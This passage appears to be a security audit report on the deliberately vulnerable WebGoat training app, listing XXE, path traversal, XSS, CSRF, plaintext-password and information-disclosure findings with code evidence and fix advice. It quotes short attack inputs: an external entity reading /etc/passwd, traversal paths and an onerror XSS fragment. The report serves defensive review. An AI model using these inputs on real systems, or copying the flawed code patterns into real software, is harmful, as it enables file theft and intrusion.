- **Explanation**: When `securityEnabled` is `false` (the default/lesson path), the `XMLInputFactory` is created with no restrictions on external DTDs/schemas and the JAXB unmarshaller is used with default settings, so attacker-controlled XML containing a DOCTYPE with external entity declarations will be processed. An attacker can supply a payload such as `<!ENTITY xxe SYSTEM "file:///etc/passwd">` and exfiltrate local files or trigger outbound requests (SSRF) through the parsed comment. Even when `securityEnabled` is `true`, the properties are set to the empty string, which is not a valid value for `ACCESS_EXTERNAL_DTD`/`ACCESS_EXTERNAL_SCHEMA` (expected `"all"`/`"none"`), so the intended protection is ineffective/unreliable. The JAXB unmarshaller itself is also never configured to disable external entities, so the protection depends entirely on the (broken) `XMLInputFactory` settings.

### [LOW] Per-user comment lookup uses wrong key type, causing comment loss/overwrite
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:91`
- **CWE**: CWE-20
- **Evidence**:
```
      var comments = userComments.getOrDefault(user.getUsername(), new Comments());
      comments.add(comment);
      userComments.put(user, comments);
```
- **Explanation**: `userComments` is keyed by `WebGoatUser`, but the lookup passes `user.getUsername()` (a `String`). The lookup never matches, so a fresh `Comments` list is created on every call and then stored under the user key, overwriting any previously stored per-user comments. This is a logic/integrity flaw rather than a direct exploit, but it means per-user comment data is silently discarded and the map grows with stale entries.

_No other vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java

### [LOW] Stack trace returned to client in error response
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:66`
- **CWE**: CWE-209
- **Evidence**:
```
        } catch (Exception e) {
          String error = ExceptionUtils.getStackTrace(e);
          attackResult = failed(this).feedback("xxe.content.type.feedback.xml").output(error).build();
        }
```
- **Explanation**: The raw stack trace of any exception thrown during XML parsing is serialized into the HTTP response returned to the caller. An attacker can trigger parse failures and harvest internal class names, package paths, library versions, and file locations, which aids further exploitation or reconnaissance. The error output should be logged server-side and replaced with a generic message.

Note: The XML parsing path itself is the intentional, by-design XXE exercise of the WebGoat training lesson (the `parseXml` call is the lesson's attack surface), so it is not reported as a defect here.

## src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java

### [HIGH] XML External Entity (XXE) injection via untrusted XML parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:54`
- **CWE**: CWE-611
- **Evidence**:
```
var comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The endpoint accepts an arbitrary `@RequestBody String commentStr` and passes it to `comments.parseXml(commentStr, false)`. The `false` flag indicates the parser is invoked without XXE protection, so attacker-controlled XML can trigger external entity resolution (e.g., `file:` URLs, remote DTDs). An attacker can read local files or make outbound requests through the server. Note: this is the intentional design of the WebGoat XXE lesson (a deliberately vulnerable training app), but as written the endpoint is genuinely exploitable and must never be deployed outside the training environment.

### [LOW] Internal stack trace disclosure to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:60`
- **CWE**: CWE-209
- **Evidence**:
```
error = ExceptionUtils.getStackTrace(e);
```
- **Explanation**: The raw stack trace of any exception (including parser errors revealing internal class names, paths, and library versions) is returned in the JSON response to the caller. This leaks implementation details that can aid further exploitation. In a production context this should be replaced with a generic error message and server-side logging.

## src/main/java/org/owasp/webgoat/webwolf/FileServer.java

### [HIGH] Path traversal in file upload via unsanitized original filename
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:91`
- **CWE**: CWE-22
- **Evidence**:
```
var destinationFile = destinationDir.toPath().resolve(multipartFile.getOriginalFilename());
Files.deleteIfExists(destinationFile);
Files.copy(is, destinationFile);
```
- **Explanation**: The attacker-controlled `multipartFile.getOriginalFilename()` is used directly in `Path.resolve()` without stripping directory components or validating the result stays within `destinationDir`. A filename like `../../../etc/cron.d/evil` (or an absolute path) resolves outside the intended upload directory, allowing arbitrary file write/overwrite (and `Files.deleteIfExists` can delete existing files). This can lead to overwriting application files, cron jobs, or other sensitive files with attacker-controlled content.

### [MEDIUM] Server file-system location disclosure
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:68`
- **CWE**: CWE-200
- **Evidence**:
```
@RequestMapping(
    path = "/file-server-location",
    consumes = ALL_VALUE,
    produces = MediaType.TEXT_PLAIN_VALUE)
@ResponseBody
public String getFileLocation() {
  return fileLocation;
}
```
- **Explanation**: The endpoint returns the absolute server-side upload directory path to any caller (no authentication check), leaking internal filesystem layout that aids further attacks (e.g., path traversal targeting, information gathering).

### [LOW] Username used unsanitized in file path and generated link
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:86`
- **CWE**: CWE-22
- **Evidence**:
```
var destinationDir = new File(fileLocation, username);
```
- **Explanation**: The authenticated username is concatenated into the destination path without validation. If a username contains path separators or `..` segments, the upload directory can escape `fileLocation`, compounding the traversal risk above. (Impact depends on how usernames are constrained by the authentication layer.)

## src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java

### [HIGH] Path traversal / arbitrary file read via `/files/**` resource handler
- **File**: `src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java:25`
- **CWE**: CWE-22
- **Evidence**:
```
registry.addResourceHandler("/files/**").addResourceLocations("file:///" + fileLocation + "/");
```
- **Explanation**: The handler exposes the configured filesystem directory over HTTP at `/files/**`. The `**` pattern captures the remainder of the URL and Spring's resource handler resolves it against the `file:///` location without normalizing or rejecting `..` segments, so a request such as `/files/../../etc/passwd` (or encoded variants) can escape the intended directory and read arbitrary files readable by the application process. Impact: unauthorized disclosure of sensitive files (credentials, config, source, OS files).

## src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java

### [HIGH] CSRF protection disabled
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:47`
- **CWE**: CWE-352
- **Evidence**:
```
.csrf(csrf -> csrf.disable())
```
- **Explanation**: Disabling CSRF protection removes the anti-forgery token check for all state-changing requests. An attacker can craft cross-site requests (e.g., forms or fetches) that trigger authenticated actions such as file uploads, file deletion, or request creation on behalf of a logged-in user, since the session cookie is sent automatically.

### [HIGH] Plaintext password encoder (NoOpPasswordEncoder)
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:85`
- **CWE**: CWE-256
- **Evidence**:
```
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: The application uses a no-op password encoder, meaning passwords are stored and compared in plaintext. Anyone with access to the user store (or logs/backups) can read credentials directly, and authentication provides no protection against credential disclosure.

### [MEDIUM] Unauthenticated POST access to file/request endpoints
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:44`
- **CWE**: CWE-306
- **Evidence**:
```
auth.requestMatchers(HttpMethod.POST, "/files", "/requests").permitAll();
```
- **Explanation**: POST requests to `/files` and `/requests` are permitted without authentication. An unauthenticated attacker can submit file uploads/requests directly, bypassing the intended authenticated-only access control and potentially triggering file-handling or request-processing logic (e.g., uploading files, creating requests) without credentials.

### [LOW] Unauthenticated GET access to file-related endpoints
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:37`
- **CWE**: CWE-284
- **Evidence**:
```
auth.requestMatchers(
        HttpMethod.GET,
        "/fileupload/**",
        "/files/**",
        "/landing/**",
        "/PasswordReset/**")
    .permitAll();
```
- **Explanation**: GET requests to `/files/**` and `/fileupload/**` are permitted without authentication. If these endpoints serve or expose stored files, unauthenticated users can read files that should be restricted to authenticated users.

## src/main/java/org/owasp/webgoat/webwolf/user/UserService.java

_No vulnerabilities found._

## src/main/resources/application-webgoat.properties

### [HIGH] Management endpoints exposed with sensitive details (env, configprops, health)
- **File**: `src/main/resources/application-webgoat.properties:82`
- **CWE**: CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor)
- **Evidence**:
```
management.health.db.enabled=true
management.endpoint.health.show-details=always
management.endpoints.web.exposure.include=env, health,configprops
```
- **Explanation**: The `env` and `configprops` endpoints expose the full environment and all configuration properties (including any secrets injected via environment variables, e.g. `WEBGOAT_KEYSTORE_PASSWORD`, `WEBGOAT_OAUTH_CLIENTSECRET`), and `health` shows details always. If this profile is deployed beyond a local training instance, an unauthenticated attacker can enumerate secrets and internal configuration.

### [MEDIUM] Stack traces included in error responses
- **File**: `src/main/resources/application-webgoat.properties:1`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```
spring.web.error.include-stacktrace=always
```
- **Explanation**: `include-stacktrace=always` causes full stack traces (class names, file paths, internal structure) to be returned to clients on errors, aiding attackers in mapping the application and its dependencies.

### [MEDIUM] Hardcoded default SSL keystore password
- **File**: `src/main/resources/application-webgoat.properties:14`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
server.ssl.key-store-password=${WEBGOAT_KEYSTORE_PASSWORD:password}
```
- **Explanation**: The default keystore password is the well-known literal `password`. If SSL is enabled without overriding `WEBGOAT_KEYSTORE_PASSWORD`, the bundled keystore (`classpath:goatkeystore.pkcs12`) is protected by a publicly known credential, allowing anyone to extract the private key and impersonate the server.

### [LOW] Default OAuth client credentials
- **File**: `src/main/resources/application-webgoat.properties:84-85`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
spring.security.oauth2.client.registration.github.client-id=${WEBGOAT_OAUTH_CLIENTID:dummy}
spring.security.oauth2.client.registration.github.client-secret=${WEBGOAT_OAUTH_CLIENTSECRET:dummy}
```
- **Explanation**: The OAuth client id/secret default to the literal `dummy`. If the environment variables are not set, the application runs with predictable, non-secret credentials, which can cause authentication flows to fail open or be misconfigured rather than fail closed.

## src/main/resources/lessons/jwt/js/jwt-refresh.js

### [HIGH] Hardcoded password in client-side JavaScript
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:10`
- **CWE**: CWE-798
- **Evidence**:
```
data: JSON.stringify({user: user, password: "bm5nhSkxCXZkKRy4"})
```
- **Explanation**: The credential is embedded in shipped client-side code, so anyone who can view the page source or the file can extract it and reuse it to authenticate as the hardcoded user.

### [LOW] Authentication tokens stored in localStorage
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:13`
- **CWE**: CWE-522
- **Evidence**:
```
localStorage.setItem('access_token', response['access_token']);
localStorage.setItem('refresh_token', response['refresh_token']);
```
- **Explanation**: Access and refresh tokens are persisted in localStorage, which is readable by any script running on the page. Any XSS or injected script can steal both tokens and use them to impersonate the user until expiry.

## src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js

### [HIGH] XSS via unsanitized server-returned feedback rendered with `.html()`
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:173`
- **CWE**: CWE-79
- **Evidence**:
```
renderFeedback: function (feedback) {
    var s = this.removeSlashesFromJSON(feedback);
    this.$curFeedback.html(polyglot.t(s) || "");
    this.$curFeedback.show(400)
},
```
- **Explanation**: `feedback` is taken directly from the AJAX response (`data.feedback`, line 120) and injected into the DOM via `.html()`. `removeSlashesFromJSON` only strips backslash escapes and `polyglot.t()` does not sanitize HTML. If the server response (or any attacker-influenced portion of it, e.g. reflected input in an attack response) contains markup such as `<img src=x onerror=...>`, it executes in the page context.

### [HIGH] XSS via unsanitized server-returned output rendered with `.html()`
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:180`
- **CWE**: CWE-79
- **Evidence**:
```
renderOutput: function (output) {
    var s = this.removeSlashesFromJSON(output);
    this.$curOutput.html(polyglot.t(s) || "");
    this.$curOutput.show(400)
},
```
- **Explanation**: `output` comes from the AJAX response (`data.output`, line 121) and is injected via `.html()` without sanitization. Attacker-controlled output (e.g., reflected attack payloads echoed by the server) can inject arbitrary HTML/JavaScript into the page.

### [MEDIUM] XSS via unsanitized model content rendered with `.html()`
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:47`
- **CWE**: CWE-79
- **Evidence**:
```
this.$el.find('.lesson-content').html(this.model.get('content'));
```
- **Explanation**: The lesson `content` from the Backbone model is inserted as raw HTML. If the content is influenced by server-side data or user input, any embedded markup/script executes in the page context.

### [LOW] XSS via unsanitized test parameter rendered with `.html()`
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:216`
- **CWE**: CWE-79
- **Evidence**:
```
showTestParam: function (param) {
    this.$el.find('.lesson-content').html('test:' + param);
},
```
- **Explanation**: `param` is concatenated into an HTML string and injected via `.html()`. If `param` is attacker-influenced, it can inject markup/script.
